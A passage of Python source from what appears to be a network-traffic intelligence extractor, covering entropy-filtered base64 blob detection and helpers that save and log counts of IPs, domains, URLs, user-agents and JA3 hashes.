        if len(bucket) >= self.max_b64:
            # Already at cap — no point regex-scanning the payload, the
            # entropy + decode work below is the most expensive part of
            # the extractor on busy traffic.
            intel.setdefault("_truncated", {})["base64_blobs"] = self.max_b64
            return
        min_len = max(self.min_b64_len, 40)
        if min_len not in _BASE64_DYNAMIC:
            _BASE64_DYNAMIC[min_len] = re.compile(
                rf"[A-Za-z0-9+/]{{{min_len},}}={{0,2}}"
            )
        _b64_pat = _BASE64_DYNAMIC[min_len]
        for m in _b64_pat.finditer(text):
            if len(bucket) >= self.max_b64:
                intel.setdefault("_truncated", {})["base64_blobs"] = self.max_b64
                return
            raw = m.group(0)
            decoded = _try_decode_base64(raw)
            if decoded is None:
                continue
            # Entropy filter: random base64 garbage has high entropy;
            # interesting payloads often have entropy 3.5–7
            ent = _shannon_entropy(decoded)
            if ent < 1.5:
                continue  # too uniform (e.g. padding)
            printable_ratio = sum(
                1 for b in decoded if 0x20 <= b < 0x7F
            ) / max(len(decoded), 1)
            entry = {
                "raw":          raw[:120] + ("…" if len(raw) > 120 else ""),
                "decoded_hex":  decoded[:64].hex(),
                "decoded_text": decoded[:200].decode("utf-8", errors="replace")
                                if printable_ratio > 0.7 else None,
                "entropy":      round(ent, 2),
                "length":       len(decoded),
            }
            bucket.append(entry)

    # ─── Helpers ──────────────────────────────────────────────────────────────

    def _keep_ip(self, ip: str) -> bool:
        if not ip:
            return False
        if self.filter_private and _is_private(ip):
            return False
        return True

    def _save(self, intel: dict, out_dir: Path):
        out_path = out_dir / "intel.json"
        with open(out_path, "w", encoding="utf-8") as f:
            json.dump(intel, f, indent=2, default=str)

    def _summarise(self, intel: dict):
        self.log.info(f"  │   IPs          : {len(intel['ips'])}")
        self.log.info(f"  │   Domains      : {len(intel['domains'])}")
        self.log.info(f"  │   URLs         : {len(intel['urls'])}")
        self.log.info(f"  │   URL-encoded  : {len(intel['url_encoded'])}")
        self.log.info(f"  │   Base64 blobs : {len(intel['base64_blobs'])}")
        self.log.info(f"  │   User-Agents  : {len(intel['user_agents'])}")
        self.log.info(f"  │   JA3 hashes   : {len(intel['ja3'])}")

        for blob in intel["base64_blobs"][:3]:
            preview = blob.get("decoded_text") or blob["decoded_hex"][:40]
            self.log.info(f"  │     B64[{blob['entropy']}ent] → {preview[:60]}")

        for enc in intel["url_encoded"][:3]:
            self.log.info(f"  │     URLdec → {enc['decoded'][:80]}")
